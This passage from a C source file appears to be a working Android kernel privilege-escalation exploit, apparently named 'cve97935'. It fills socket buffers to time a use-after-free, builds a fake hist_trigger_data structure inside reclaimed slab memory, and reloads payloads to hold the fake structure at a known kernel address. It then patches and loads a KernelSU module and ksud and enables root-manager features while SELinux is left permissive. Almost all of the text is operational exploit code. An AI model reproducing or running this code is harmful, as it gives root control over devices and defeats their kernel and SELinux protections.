	return NULL;
}

static int s4_setup(void)
{
	char one = 'x';

	/* Full worker set again: the earlier 10->3 trim saved only ~2-4 ms and
	 * one clean boot panicked somewhere in the S1/fake-D phase; keep every
	 * reclaim retry while we diagnose. */
	g_s4_n = S4_WORKERS;
	for (int i = 0; i < g_s4_n; i++) {
		struct s4ctx *c = &g_s4[i];
		struct sockaddr_un wa;
		int rcv, snd, wr;
		int filled = 0;

		memset(c, 0, sizeof(*c));
		c->s1_fd = -1;
		c->addrlen = fill_abstract(&c->addr, "d", i);
		c->warm_addrlen = fill_abstract(&wa, "w", i);
		c->warm_addr = wa;

		rcv = socket(AF_UNIX, SOCK_DGRAM | SOCK_CLOEXEC, 0);
		snd = socket(AF_UNIX, SOCK_DGRAM | SOCK_CLOEXEC, 0);
		wr = socket(AF_UNIX, SOCK_DGRAM | SOCK_CLOEXEC, 0);
		if (rcv < 0 || snd < 0 || wr < 0)
			FAIL("s4 socket() errno=%d", errno);
		if (bind(rcv, (struct sockaddr *)&c->addr, c->addrlen) != 0)
			FAIL("s4 bind errno=%d", errno);
		if (bind(wr, (struct sockaddr *)&wa, c->warm_addrlen) != 0)
			FAIL("s4 warm bind errno=%d", errno);
		c->send_fd = snd;
		c->warm_rcv_fd = wr;

		/* Fill the sender's wmem (sk_sndbuf=229376) until EAGAIN.
		 * max_dgram_qlen on this device is 2400, so the receiver queue
		 * alone would need >2400 dgrams; charging ~300 skbs to the
		 * sender's wmem makes the blocking sendmsg wait inside
		 * sock_alloc_send_pskb (after sock_kmalloc(124) already ran). */
		for (int k = 0; k < 5000; k++) {
			ssize_t r = sendto(snd, &one, 1, MSG_DONTWAIT,
					   (struct sockaddr *)&c->addr,
					   c->addrlen);

			if (r < 0) {
				if (errno == EAGAIN || errno == EWOULDBLOCK)
					break;
				FAIL("s4 fill errno=%d", errno);
			}
			filled++;
		}
		if (i == 0)
			logmsg("[*] s4[0] wmem filled with %d dgrams\n", filled);
		if (filled < 11)
			logmsg("[!] s4[%d] warning: queue filled=%d\n", i,
			       filled);

		if (i == 0 && g_enforcing) {
			c->s1_fd = open(TRIGGER_PATH, O_WRONLY | O_CLOEXEC);
			if (c->s1_fd < 0)
				FAIL("s4[0] open trigger fd errno=%d", errno);
		}
		pthread_mutex_init(&c->mu, NULL);
		pthread_cond_init(&c->cv, NULL);
		if (pthread_create(&c->th, NULL, s4_worker, c) != 0)
			FAIL("s4 pthread_create failed");
	}
	for (int w = 0; w < 3000; w++) {
		int all = 1;

		for (int i = 0; i < g_s4_n; i++)
			if (!g_s4[i].ready)
				all = 0;
		if (all)
			break;
		usleep(1000);
	}
	for (int i = 0; i < g_s4_n; i++)
		if (!g_s4[i].ready)
			FAIL("s4[%d] worker not ready", i);
	logmsg("[*] s4 %d workers ready (queues full)\n", g_s4_n);
	return 0;
}

static int s4_fire_one(int idx, const uint8_t payload[124])
{
	struct s4ctx *c = &g_s4[idx];

	if (c->go)
		return -1;
	memcpy(c->payload, payload, 124);
	__sync_synchronize();
	pthread_mutex_lock(&c->mu);
	c->go = 1;
	pthread_cond_signal(&c->cv);
	pthread_mutex_unlock(&c->mu);
	for (int i = 0; i < 3000; i++) {
		if (c->started)
			break;
		usleep(1000);
	}
	if (!c->started)
		return -2;
	usleep(3000);	/* let sendmsg reach sock_kmalloc + block */
	if (c->done) {
		logmsg("[!] s4[%d] sendmsg returned early errno=%d\n", idx,
		       c->err);
		return -3;
	}
	return 0;
}

/* ------------------------------------------------------------------ */
/* fake H payload builder (1600-byte AF_UNIX dgram skb data)           */
/* ------------------------------------------------------------------ */
#define FAKE_H_LEN 1600
/* Spare bytes inside the fake H payload hold the named-trigger name string
 * ("name=foo\0", 9 bytes).  fake D->name points here (H + FAKE_H_NAME_OFF),
 * so the pre-S1 fake D never needs to know its own address. */
#define FAKE_H_NAME_OFF 0x4f0

static void put64(uint8_t *b, size_t off, uint64_t v)
{
	memcpy(b + off, &v, 8);
}

static void put32(uint8_t *b, size_t off, uint32_t v)
{
	memcpy(b + off, &v, 4);
}

/* Magic word at H+0x400 (= hf_key.operands[1], never read when fn=CONST).
 * kmalloc-2k's SLUB freepointer sits at offset 0x400 inside a freed chunk,
 * so a kread of this word tells "allocated with payload" vs "freed". */
#define FAKE_H_MAGIC 0xa5b6c7d8e9f0a1b2ULL

/*
 * Fake hist_trigger_data layout (all inside one 1600-byte skb data buffer):
 *   0x000 fields[0..3] = hitcount, var x0, var x1(or sum), key common_pid
 *   0x0b0 n_vals=3 n_keys=1 n_fields=4 key_size=8 n_sort_keys=1 map=H+0x500
 *   0x1d0 hf hitcount (flags=1, fn=CONST, size=8)
 *   0x280 hf var "x0": field=H+0x480, flags=0x1000, fn=CONST, size=4,
 *         is_signed=1, var.name=H+0x4e0, var.idx=0, constant=v0
 *   0x330 hf var "x1": same, var.name=H+0x4e8, var.idx=1, constant=v1
 *         (single-var variant: flags=1 hitcount-like, never writes)
 *   0x3d8 hf key: flags=2, field=H+0x480, size=8, is_signed=1, const=0x1234
 *   0x400 magic (overwritten by SLUB freepointer when the chunk is freed)
 *   0x480 fake ftrace_event_field (name "common_pid", type "int", size 4,
 *         is_signed 1) — compared by hist_trigger_match via compatible_field()
 *   0x4c0 "common_pid\0"; 0x4d0 "int\0"; 0x4e0 "x0\0"; 0x4e8 "x1\0"
 *   0x500 tracing_map: key_size=8 map_bits=7 map_size=1 max_elts=1
 *         elts=H+0x600 map=H+0x5d8 ops=0 n_vars=(1|2)
 *   0x5d8 map array obj -> pages slot 0x5d0 -> entry 0x620
 *   0x600 elts array obj -> pages slot 0x5f8 -> elt slot 0x630
 *   0x100 tracing_map_elt: map, fields=H+0x130, vars=target,
 *         var_set=H+0x160, key=H+0x168, private_data=H+0x188
 *   0x130 sum fields array (reuses unused var_refs[16] area)
 *   0x160 var_set bytes; 0x168 key buffer; 0x188 hist_elt_data
 *         (all offsets stay < 0x640 = FAKE_H_LEN: skb data is only 1600 B,
 *          bytes 1600..2047 are skb_shared_info, NOT ours)
 */
static void build_fake_h_gen(uint8_t *b, uint64_t H, int two_vars,
			     uint64_t target, uint64_t v0, uint64_t v1)
{
	memset(b, 0, FAKE_H_LEN);

	/* Safety structs for post-T2 kernel paths (never read by the fire):
	 *  0x020 fake trace_event_file (0x60 bytes, 0x020..0x07f); its first
	 *        16 bytes double as the empty hist_vars list_head of the fake
	 *        trace_array: tr @+0x28 (0x048) = H - 0x108 so
	 *        &fake_tr->hist_vars == (H - 0x108) + TA_HIST_VARS == H + 0x020
	 *        (self-pointing empty list -> check_var_refs(fake H) is safe)
	 *  0x080 fake hist_trigger_attrs (0x080..0x0af, zeroed): clock @0x0a0
	 *        = 0, ts_in_usecs @0x0ab = 0, no_hitcount @0x0ac = 0; map_bits
	 *        @0x0b0 overlaps n_vals (3) but is never read after parse.
	 * -> event_hist_trigger_print() on T2 (cat rss_stat/trigger) and
	 *    check_var_refs(fake H) during hist trigger removal are safe. */
	put64(b, 0x020, H + 0x020);
	put64(b, 0x028, H + 0x020);
	put64(b, 0x048, H - 0x108);
	put64(b, HTD_EVENT_FILE, H + 0x020);
	put64(b, HTD_ATTRS, H + 0x080);

	put64(b, HTD_FIELDS + 0, H + 0x1d0);
	put64(b, HTD_FIELDS + 8, H + 0x280);
	put64(b, HTD_FIELDS + 16, H + 0x330);
	put64(b, HTD_FIELDS + 24, H + 0x3d8);
	put32(b, HTD_N_VALS, 3);
	put32(b, HTD_N_KEYS, 1);
	put32(b, HTD_N_FIELDS, 4);
	put32(b, HTD_N_VARS, two_vars ? 2 : 1);
	put32(b, HTD_N_VAR_STR, 0);
	put32(b, HTD_KEY_SIZE, 8);
	put32(b, HTD_N_SORT_KEYS, 1);
	put64(b, HTD_MAP, H + 0x500);
	put32(b, HTD_N_VAR_REFS, 0);
	put32(b, HTD_N_ACTIONS, 0);
	put32(b, HTD_N_FIELD_VARS, 0);

	/* hf hitcount @0x1d0 */
	put64(b, 0x1d0 + HF_FLAGS, HF_FL_HITCOUNT);
	put32(b, 0x1d0 + HF_FN_NUM, HF_FN_CONST);
	put32(b, 0x1d0 + HF_SIZE_OFF, 8);

	/* hf var x0 @0x280 -> var.idx 0, constant v0 */
	put64(b, 0x280 + HF_FIELD, H + 0x480);
	put64(b, 0x280 + HF_FLAGS, HF_FL_VAR);
	put32(b, 0x280 + HF_FN_NUM, HF_FN_CONST);
	put32(b, 0x280 + HF_SIZE_OFF, 4);
	put32(b, 0x280 + HF_IS_SIGNED, 1);
	put64(b, 0x280 + HF_VAR_NAME, H + 0x4e0);
	put32(b, 0x280 + HF_VAR_IDX, 0);
	put64(b, 0x280 + HF_CONSTANT, v0);

	/* hf @0x330: var x1 -> var.idx 1 (two_vars) or inert sum field */
	put64(b, 0x330 + HF_FIELD, H + 0x480);
	put64(b, 0x330 + HF_FLAGS, two_vars ? HF_FL_VAR : HF_FL_HITCOUNT);
	put32(b, 0x330 + HF_FN_NUM, HF_FN_CONST);
	put32(b, 0x330 + HF_SIZE_OFF, two_vars ? 4 : 8);
	put32(b, 0x330 + HF_IS_SIGNED, two_vars ? 1 : 0);
	if (two_vars) {
		put64(b, 0x330 + HF_VAR_NAME, H + 0x4e8);
		put32(b, 0x330 + HF_VAR_IDX, 1);
		put64(b, 0x330 + HF_CONSTANT, v1);
	}

	/* hf key @0x3d8: common_pid (flags=2), size 8, const=0x1234 */
	put64(b, 0x3d8 + HF_FIELD, H + 0x480);
	put64(b, 0x3d8 + HF_FLAGS, HF_FL_KEY);
	put32(b, 0x3d8 + HF_FN_NUM, HF_FN_CONST);
	put32(b, 0x3d8 + HF_SIZE_OFF, 8);
	put32(b, 0x3d8 + HF_IS_SIGNED, 1);
	put64(b, 0x3d8 + HF_CONSTANT, 0x1234);
	put64(b, 0x400, FAKE_H_MAGIC);

	/* fake ftrace_event_field @0x480 */
	put64(b, 0x480 + FEF_NAME, H + 0x4c0);
	put64(b, 0x480 + FEF_TYPE, H + 0x4d0);
	put32(b, 0x480 + 0x24, 0);
	put32(b, 0x480 + FEF_SIZE_OFF, 4);
	put32(b, 0x480 + FEF_IS_SIGNED, 1);
	memcpy(b + 0x4c0, "common_pid", 11);
	memcpy(b + 0x4d0, "int", 4);
	memcpy(b + 0x4e0, "x0", 3);
	memcpy(b + 0x4e8, "x1", 3);
	memcpy(b + FAKE_H_NAME_OFF, "name=foo", 9);

	/* fake tracing_map @0x500 */
	put32(b, 0x500 + TM_KEY_SIZE, 8);
	put32(b, 0x500 + TM_MAP_BITS, 7);
	put32(b, 0x500 + TM_MAP_SIZE, 1);
	put32(b, 0x500 + TM_MAX_ELTS, 1);
	put32(b, 0x500 + TM_NEXT_ELT, 0);
	put64(b, 0x500 + TM_ELTS, H + 0x600);
	put64(b, 0x500 + TM_MAP, H + 0x5d8);
	put64(b, 0x500 + TM_OPS, 0);
	put32(b, 0x500 + 0xb4, two_vars ? 2 : 1);	/* map->n_vars */

	/* map array @0x5d8 -> slot 0x5d0 -> entry 0x620 */
	put32(b, 0x5d8 + TMA_N_PAGES, 1);
	put64(b, 0x5d8 + TMA_PAGES, H + 0x5d0);
	put64(b, 0x5d0, H + 0x620);
	/* elts array @0x600 -> slot 0x5f8 -> elt slot 0x630 */
	put32(b, 0x600 + TMA_N_PAGES, 1);
	put64(b, 0x600 + TMA_PAGES, H + 0x5f8);
	put64(b, 0x5f8, H + 0x630);
	/* elt slot @0x630 -> elt @0x100 (all must stay < 0x640 = 1600!) */
	put64(b, 0x630, H + 0x100);

	/* fake tracing_map_elt @0x100 (reuses unused var_refs[16] area).
	 * fields[3] @0x130 (reuses var_refs tail), var_set @0x160,
	 * key buffer @0x168, hist_elt_data @0x188 (unused actions[] area;
	 * n_var_refs=0 and n_actions=0 so neither array is ever read). */
	put64(b, 0x100 + TE_MAP, H + 0x500);
	put64(b, 0x100 + TE_FIELDS, H + 0x130);
	put64(b, 0x100 + TE_VARS, target);
	put64(b, 0x100 + TE_VAR_SET, H + 0x160);
	put64(b, 0x100 + TE_KEY, H + 0x168);
	put64(b, 0x100 + TE_PRIVATE_DATA, H + 0x188);
}

static void build_fake_h(uint8_t *b, uint64_t H, uint64_t target,
			 uint64_t value)
{
	build_fake_h_gen(b, H, 0, target, value, value);
}

static void build_fake_h2(uint8_t *b, uint64_t H, uint64_t target,
			  uint64_t v0, uint64_t v1)
{
	build_fake_h_gen(b, H, 1, target, v0, v1);
}

/* ------------------------------------------------------------------ */
/* bundle preparation (ko-dynpatch kopatch with live slide)             */
/* ------------------------------------------------------------------ */
static int meta_value(const char *meta_path, const char *key, char *out,
		      size_t out_size)
{
	FILE *f = fopen(meta_path, "r");
	char line[1024];
	size_t kl = strlen(key);

	out[0] = 0;
	if (!f)
		return -1;
	while (fgets(line, sizeof(line), f)) {
		char *nl;

		if (strncmp(line, key, kl) != 0 || line[kl] != '=')
			continue;
		snprintf(out, out_size, "%s", line + kl + 1);
		nl = strchr(out, '\n');
		if (nl)
			*nl = 0;
		nl = strchr(out, '\r');
		if (nl)
			*nl = 0;
		fclose(f);
		return 0;
	}
	fclose(f);
	return -1;
}

static char g_bundle_flavor[128];
static char g_bundle_id[128];
static char g_bundle_pkg[128];

/* Start the kopatch child in the background (pinned to a big core that is
 * neither CPU_A nor CPU_B): its ~29 ms of work then overlaps S1..S7.
 * bundle_prep_finish() waits for it and validates the gates right before
 * dynload. */
static int bundle_prep_start(const char *bundle, const char *out_dir,
			     uint64_t slide)
{
	char meta_path[512], release[128];
	char ko_path[512], syms_path[512], kopatch_path[512];
	char slide_str[32];
	pid_t pid;

	if (!bundle || !*bundle)
		return 0;
	snprintf(meta_path, sizeof(meta_path), "%s/meta", bundle);
	if (meta_value(meta_path, "RELEASE", release, sizeof(release)) != 0)
		FAIL("bundle meta RELEASE missing");
	if (strcmp(release, TARGET_RELEASE) != 0)
		FAIL("bundle release mismatch: %s vs %s", release,
		     TARGET_RELEASE);
	(void)meta_value(meta_path, "FLAVOR", g_bundle_flavor,
			 sizeof(g_bundle_flavor));
	(void)meta_value(meta_path, "ID", g_bundle_id, sizeof(g_bundle_id));
	if (meta_value(meta_path, "PACKAGE", g_bundle_pkg,
		       sizeof(g_bundle_pkg)) != 0 || !g_bundle_pkg[0])
		snprintf(g_bundle_pkg, sizeof(g_bundle_pkg), "com.sukisu.nova");
	snprintf(ko_path, sizeof(ko_path), "%s/manager.ko", bundle);
	snprintf(syms_path, sizeof(syms_path), "%s/syms.txt", bundle);
	snprintf(kopatch_path, sizeof(kopatch_path), "%s/kopatch", bundle);
	snprintf(g_hook_path, sizeof(g_hook_path), "%s/ksuhook.ko", bundle);
	snprintf(g_ksud_src, sizeof(g_ksud_src), "%s/ksud", bundle);
	if (access(ko_path, R_OK) || access(syms_path, R_OK) ||
	    access(kopatch_path, X_OK) || access(g_ksud_src, R_OK))
		FAIL("bundle incomplete in %s", bundle);
	/* 6.6.139 bundles have no ksuhook companion: optional. */
	if (access(g_hook_path, R_OK) != 0)
		g_hook_path[0] = 0;
	if (mkdir(out_dir, 0700) != 0 && errno != EEXIST)
		FAIL("mkdir %s errno=%d", out_dir, errno);
	snprintf(g_ko_patched, sizeof(g_ko_patched), "%s/ko.patched.ko",
		 out_dir);
	snprintf(g_param_path, sizeof(g_param_path), "%s/ksu.param",
		 out_dir);
	snprintf(g_kopatch_log, sizeof(g_kopatch_log), "%s/kopatch.log",
		 out_dir);
	{
		FILE *pf = fopen(g_param_path, "w");
		const char *param = getenv("CVE97935_KSU_PARAM");

		if (!param || !*param)
			param = "allow_shell=1";
		if (pf) {
			fputs(param, pf);
			fputs("\n", pf);
			fclose(pf);
		}
	}
	snprintf(slide_str, sizeof(slide_str), "0x%llx",
		 (unsigned long long)slide);
	pid = fork();
	if (pid < 0)
		FAIL("fork failed");
	if (pid == 0) {
		bool fina = g_bundle_flavor[0] &&
			    strcmp(g_bundle_flavor, "fina") == 0;
		int logfd;

		/* keep kopatch off CPU_A/CPU_B slab freelists */
		(void)pin_cpu(g_helper_cpu);
		logfd = open(g_kopatch_log,
			     O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0600);
		if (logfd >= 0) {
			dup2(logfd, STDOUT_FILENO);
			dup2(logfd, STDERR_FILENO);
			close(logfd);
		}
		if (fina) {
			char *const av[] = {
				kopatch_path, ko_path, g_ko_patched, syms_path,
				slide_str, release,
				(char *)"--no-verify", NULL
			};
			/* enforcing path: KO_PATCH_TRACK=0 keeps track_throne on
			 * ksu_cred (ksu domain, packages.list readable under
			 * enforcing); KO_PATCH_SKIP_HB=1 skips the hb-patchko
			 * getenforce branch flip (stock branch skips setenforce
			 * when enforcing=1, avoiding a spurious "Permissive
			 * SELinux, enforcing" log and needless code patch). */
			char *const ev[] = { (char *)"PATH=/system/bin:/system/xbin:/system_ext/bin", (char *)"ANDROID_ROOT=/system", (char *)"ANDROID_DATA=/data", g_enforcing ? (char *)"KO_PATCH_TRACK=0" : NULL, g_enforcing ? (char *)"KO_PATCH_SKIP_HB=1" : NULL, NULL };

			execve(kopatch_path, av, ev);
		} else if (g_bundle_flavor[0]) {
			char *const av[] = {
				kopatch_path, ko_path, g_ko_patched, syms_path,
				slide_str, release, (char *)"--no-verify",
				(char *)"--no-track",
				(char *)"--flavor", g_bundle_flavor, NULL
			};
			/* enforcing path: KO_PATCH_TRACK=0 keeps track_throne on
			 * ksu_cred (ksu domain, packages.list readable under
			 * enforcing); KO_PATCH_SKIP_HB=1 skips the hb-patchko
			 * getenforce branch flip (stock branch skips setenforce
			 * when enforcing=1, avoiding a spurious "Permissive
			 * SELinux, enforcing" log and needless code patch). */
			char *const ev[] = { (char *)"PATH=/system/bin:/system/xbin:/system_ext/bin", (char *)"ANDROID_ROOT=/system", (char *)"ANDROID_DATA=/data", g_enforcing ? (char *)"KO_PATCH_TRACK=0" : NULL, g_enforcing ? (char *)"KO_PATCH_SKIP_HB=1" : NULL, NULL };

			execve(kopatch_path, av, ev);
		} else {
			char *const av[] = {
				kopatch_path, ko_path, g_ko_patched, syms_path,
				slide_str, release, (char *)"--no-verify",
				(char *)"--no-track", NULL
			};
			/* enforcing path: KO_PATCH_TRACK=0 keeps track_throne on
			 * ksu_cred (ksu domain, packages.list readable under
			 * enforcing); KO_PATCH_SKIP_HB=1 skips the hb-patchko
			 * getenforce branch flip (stock branch skips setenforce
			 * when enforcing=1, avoiding a spurious "Permissive
			 * SELinux, enforcing" log and needless code patch). */
			char *const ev[] = { (char *)"PATH=/system/bin:/system/xbin:/system_ext/bin", (char *)"ANDROID_ROOT=/system", (char *)"ANDROID_DATA=/data", g_enforcing ? (char *)"KO_PATCH_TRACK=0" : NULL, g_enforcing ? (char *)"KO_PATCH_SKIP_HB=1" : NULL, NULL };

			execve(kopatch_path, av, ev);
		}
		_exit(127);
	}
	g_kopatch_pid = pid;
	g_kopatch_pending = true;
	logmsg("[*] BUNDLE prep started (kopatch pid=%d on CPU %d)\n",
	       (int)pid, g_helper_cpu);
	return 0;
}

/* Wait for the async kopatch and check its gates.  Never FAIL(): this runs
 * after S1 (g_t2_live) and a failure must not park. */
static int bundle_prep_finish(void)
{
	int status, rc;
	bool patched = false, missing_bad = false;
	bool fina = g_bundle_flavor[0] &&
		    strcmp(g_bundle_flavor, "fina") == 0;
	bool track_ok = !fina;
	FILE *f;
	char line[1024];

	if (!g_kopatch_pending)
		return g_bundle_ready ? 0 : -1;
	g_kopatch_pending = false;
	rc = waitpid(g_kopatch_pid, &status, 0);
	if (rc != g_kopatch_pid || !WIFEXITED(status) || WEXITSTATUS(status) != 0) {
		logmsg("[-] BUNDLE prep: kopatch failed status=%d (see %s)\n",
		       status, g_kopatch_log);
		return -1;
	}
	f = fopen(g_kopatch_log, "r");
	if (f) {
		while (fgets(line, sizeof(line), f)) {
			if (strstr(line, "PATCHED=") &&
			    strstr(line, "MISSING=0"))
				patched = true;
			if (strstr(line, "MISSING=") &&
			    !strstr(line, "MISSING=0"))
				missing_bad = true;
			if (strstr(line, "TRACK_THRONE=patched") ||
			    strstr(line, "TRACK_THRONE=already"))
				track_ok = true;
		}
		fclose(f);
	}
	if (!patched || missing_bad) {
		logmsg("[-] BUNDLE prep: kopatch gate failed (patched=%d bad=%d)\n",
		       patched, missing_bad);
		return -1;
	}
	if (!track_ok) {
		logmsg("[-] BUNDLE prep: track_throne gate failed (fina)\n");
		return -1;
	}
	g_bundle_ready = true;
	logmsg("[+] BUNDLE ready id=%s flavor=%s pkg=%s ko=%s hook=%s ksud=%s param=%s\n",
	       g_bundle_id[0] ? g_bundle_id : "?",
	       g_bundle_flavor[0] ? g_bundle_flavor : "?", g_bundle_pkg, g_ko_patched,
	       g_hook_path, g_ksud_src, g_param_path);
	return 0;
}

static int run_dynload(void)
{
	char *av[6];

	if (!g_bundle_ready) {
		logmsg("[*] DYNLOAD skipped: no bundle\n");
		return -1;
	}
	av[0] = (char *)"dynload";
	av[1] = g_ko_patched;
	av[2] = g_hook_path;
	av[3] = g_ksud_src;
	av[4] = g_param_path;
	av[5] = NULL;
	logmsg("[*] DYNLOAD start\n");
	setenv("DYNLOAD_KEEP_PERMISSIVE", "1", 1);	/* caller restores */
	return dynload_entry(5, av);
}

/* KSU userspace stage (99490/53361 loading method), run in-process while the
 * permissive window is still open and this process is uid 0 with full caps.
 * ksud install, the feature sets and the Nova launch are independent of each
 * other (the manager is already crowned during module init), so they run
 * concurrently on any CPU; each output goes to <out>/ksu-<tag>.log. */
static pid_t run_shell_async(const char *tag, const char *cmd)
{
	char path[600];
	pid_t pid;

	if (!g_out_dir || !g_out_dir[0])
		return -1;
	snprintf(path, sizeof(path), "%s/ksu-%s.log", g_out_dir, tag);
	pid = fork();
	if (pid < 0) {
		logmsg("[-] ksu-%s fork failed errno=%d\n", tag, errno);
		return -1;
	}
	if (pid == 0) {
		int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0600);

		if (fd >= 0) {
			dup2(fd, STDOUT_FILENO);
			dup2(fd, STDERR_FILENO);
			if (fd > 2)
				close(fd);
		}
		reset_affinity_all();
		execl("/system/bin/sh", "sh", "-c", cmd, (char *)NULL);
		_exit(127);
	}
	return pid;
}

static pid_t spawn_prog_async(const char *tag, const char *path,
			      char *const argv[])
{
	char lp[600];
	pid_t pid;

	if (!g_out_dir || !g_out_dir[0])
		return -1;
	snprintf(lp, sizeof(lp), "%s/ksu-%s.log", g_out_dir, tag);
	pid = fork();
	if (pid < 0) {
		logmsg("[-] ksu-%s fork failed errno=%d\n", tag, errno);
		return -1;
	}
	if (pid == 0) {
		int fd = open(lp, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0600);

		if (fd >= 0) {
			dup2(fd, STDOUT_FILENO);
			dup2(fd, STDERR_FILENO);
			if (fd > 2)
				close(fd);
		}
		reset_affinity_all();
		execv(path, argv);
		_exit(127);
	}
	return pid;
}

static int wait_shell_logged(const char *tag, pid_t pid)
{
	int st = 0, rc;

	if (pid <= 0) {
		logmsg("[-] ksu-%s not started\n", tag);
		return -1;
	}
	if (waitpid(pid, &st, 0) != pid) {
		logmsg("[-] ksu-%s waitpid failed errno=%d\n", tag, errno);
		return -1;
	}
	rc = WIFEXITED(st) ? WEXITSTATUS(st) : -1;
	logmsg("[*] ksu-%s rc=%d (log %s/ksu-%s.log)\n", tag, rc,
	       g_out_dir ? g_out_dir : "?", tag);
	return rc;
}

static int run_shell_logged(const char *tag, const char *cmd)
{
	return wait_shell_logged(tag, run_shell_async(tag, cmd));
}

/* pid of the first process whose /proc/<pid>/comm equals @want, or 0.
 * Much cheaper than spawning `pidof` (47 ms each). */
static int scan_proc_pid(const char *want)
{
	DIR *d = opendir("/proc");
	struct dirent *de;
	size_t wl = strlen(want);
	int found = 0;

	if (!d)
		return 0;
	while ((de = readdir(d)) != NULL) {
		char path[64], buf[64];
		int fd, n;
		const char *p = de->d_name;

		if (*p < '0' || *p > '9')
			continue;
		snprintf(path, sizeof path, "/proc/%s/comm", p);
		fd = open(path, O_RDONLY | O_CLOEXEC);
		if (fd < 0)
			continue;
		n = (int)read(fd, buf, sizeof buf - 1);
		close(fd);
		if (n <= 0)
			continue;
		buf[n] = 0;
		if (strncmp(buf, want, wl) == 0 &&
		    (buf[wl] == 0 || buf[wl] == '\n')) {
			found = atoi(p);
			break;
		}
	}
	closedir(d);
	return found;
}

/* Search the kernel log tail (klogctl READ_ALL, last 256 KiB) for @needle.
 * Needs CAP_SYSLOG (init_cred has it) + permissive SELinux.  Returns 1 found,
 * 0 not found, -1 if the syscall failed.  ~8 ms, no shell. */
static int klog_has(const char *needle)
{
	size_t nl = strlen(needle);
	int n, i;

	if (!g_klog_buf)
		return -1;
	n = klogctl(3, (char *)g_klog_buf, KLOG_BUF_SIZE);
	if (n <= 0)
		return -1;
	if (nl == 0 || (size_t)n < nl)
		return 0;
	for (i = 0; i <= n - (int)nl; i++) {
		if (g_klog_buf[i] == (uint8_t)needle[0] &&
		    memcmp(g_klog_buf + i, needle, nl) == 0)
			return 1;
	}
	return 0;
}

static void ksu_userspace_stage(void)
{
	pid_t p_install, p_features, p_launch;
	char lcmd[2048], fcmd[1024], kcmd[512];
	int mgr_pid;
	const char *pkg = g_bundle_pkg[0] ? g_bundle_pkg : "com.sukisu.nova";
	char *const av_install[] = {
		(char *)"ksud", (char *)"install", NULL
	};
	/* ksud install rewrites /data/adb/ksud in place while it runs (open
	 * for write -> ETXTBSY for any concurrent exec of that path); run the
	 * feature sets from the untouched bundle copy instead. */
	const char *ks = g_ksud_src[0] ? g_ksud_src : "/data/adb/ksud";

	setenv("PATH", "/system/bin:/system/xbin", 1);
	p_install = spawn_prog_async("install", "/data/adb/ksud", av_install);
	snprintf(fcmd, sizeof fcmd,
		"PATH=/system/bin:/system/xbin; "
		"%s feature set su_compat 1; "
		"%s feature set kernel_umount 1; "
		"%s feature set selinux_hide 0; "
		"%s feature set adb_root 0",
		ks, ks, ks, ks);
	p_features = run_shell_async("features", fcmd);
	/* Resolve the launcher component via package manager, then start it.
	 * The obfuscated activity-alias name changes when Nova updates, and
	 * `cmd activity start-activity` with an implicit intent did not resolve
	 * this package on g160 (16:12 clean boot: "unable to resolve Intent"),
	 * while resolving first and starting with -n works.  The command prints
	 * "Starting: Intent ..." even when the component does not exist
	 * ("Error type 3" follows), so never trust that line alone.  monkey is
	 * the last resort. */
	snprintf(lcmd, sizeof lcmd,
		"PATH=/system/bin:/system/xbin; "
		"echo u:r:ksu:s0 > /proc/self/attr/current 2>/dev/null; "
		"COMP=$(cmd package resolve-activity --brief -a android.intent.action.MAIN "
		"-c android.intent.category.LAUNCHER -p %s 2>/dev/null | tail -1); "
		"case \"$COMP\" in "
		"  %s/*) "
		"    OUT=$(cmd activity start-activity -n \"$COMP\" 2>&1); echo \"$OUT\"; "
		"    case \"$OUT\" in *Error*|*\"does not exist\"*) "
		"      monkey -p %s -c android.intent.category.LAUNCHER 1;; esac;; "
		"  *) monkey -p %s -c android.intent.category.LAUNCHER 1;; "
		"esac", pkg, pkg, pkg, pkg);
	p_launch = run_shell_async("launch", lcmd);
	/* If Nova was already running before the module load, restart it so it
	 * picks up the crowned state.  The /proc scan runs in parallel with
	 * the three children, so it is hidden on a fresh boot. */
	mgr_pid = scan_proc_pid(pkg);
	if (mgr_pid > 0) {
		logmsg("[*] ksu: pre-existing manager pid=%d, restarting\n",
		       mgr_pid);
		snprintf(kcmd, sizeof kcmd,
			 "PATH=/system/bin:/system/xbin; "
			 "cmd activity force-stop %s", pkg);
		(void)run_shell_logged("force-stop", kcmd);
		(void)run_shell_logged("relaunch", lcmd);
	}
	(void)wait_shell_logged("install", p_install);
	(void)wait_shell_logged("features", p_features);
	(void)wait_shell_logged("launch", p_launch);
}

/* ------------------------------------------------------------------ */
/* main                                                                */
/* ------------------------------------------------------------------ */
static void usage(void)
{
	fprintf(stderr,
		"usage: %s [--check|--probe] [--bundle DIR --out DIR] [--enforcing] [--verbose]\n",
		"cve97935");
}

/*
 * Post-T2 reload: kreads are no longer safe (T2's parse leaves a dangling
 * hist_data in tr->hist_vars that check_var_refs() would dereference), so
 * replace the payload blindly.  The queue is kept at exactly one dgram:
 * recv frees the 2k chunk and the immediately following send on the same
 * pinned CPU reallocates that hot chunk with @payload (1:1 rotation), so
 * the kernel address of fake H never changes.  The old implementation
 * rotated the same dgram 64 times per call; one rotation is enough and
 * cuts the free->alloc window (and syscall count) by 64x.
 */
static int h_reload_nv(int hpair[][2], int idx, const uint8_t *payload,
		       int copies)
{
	ssize_t r;

	(void)copies;
	if (pin_cpu(g_cpu_a) != 0)
		return -1;
	r = recv(hpair[idx][1], g_raw_buf, 2048, MSG_DONTWAIT);
	if (r < 0 && errno != EAGAIN) {
		logmsg("[!] h_reload_nv recv errno=%d\n", errno);
		return -1;
	}
	if (send(hpair[idx][0], payload, FAKE_H_LEN, 0) != FAKE_H_LEN) {
		logmsg("[!] h_reload_nv send errno=%d\n", errno);
		return -1;
	}
	if (pin_cpu(g_cpu_b) != 0)
		return -1;
	return 0;
}

/*
 * Pre-S1: put a placeholder 1600 B dgram on hpair[0] (single queued skb),
 * find its skb->data address through our own fd table, then replace the
 * payload in place (1:1 rotation keeps the address) with a fake H built
 * for that address.  Verifies fields[0] (== data + 0x1d0, unique per
 * address) via a single kread after the reload, then returns the address.
 * This gives the enforcing path a controlled fake hist_trigger_data with a
 * known kernel address BEFORE S1 frees the original D/H, so no kread is
 * needed while named_triggers dangles on the freed D.
 *
 * The placeholder is sent on CPU_A (the same CPU h_reload_nv pins for its
 * recv/send).  kreads before this call leave the main thread on CPU_B; if
 * the placeholder skb data were allocated on CPU_B, freeing it on CPU_A
 * would not put it on CPU_A's per-cpu freelist and the first reload would
 * deterministically miss (the old try-1 failure).
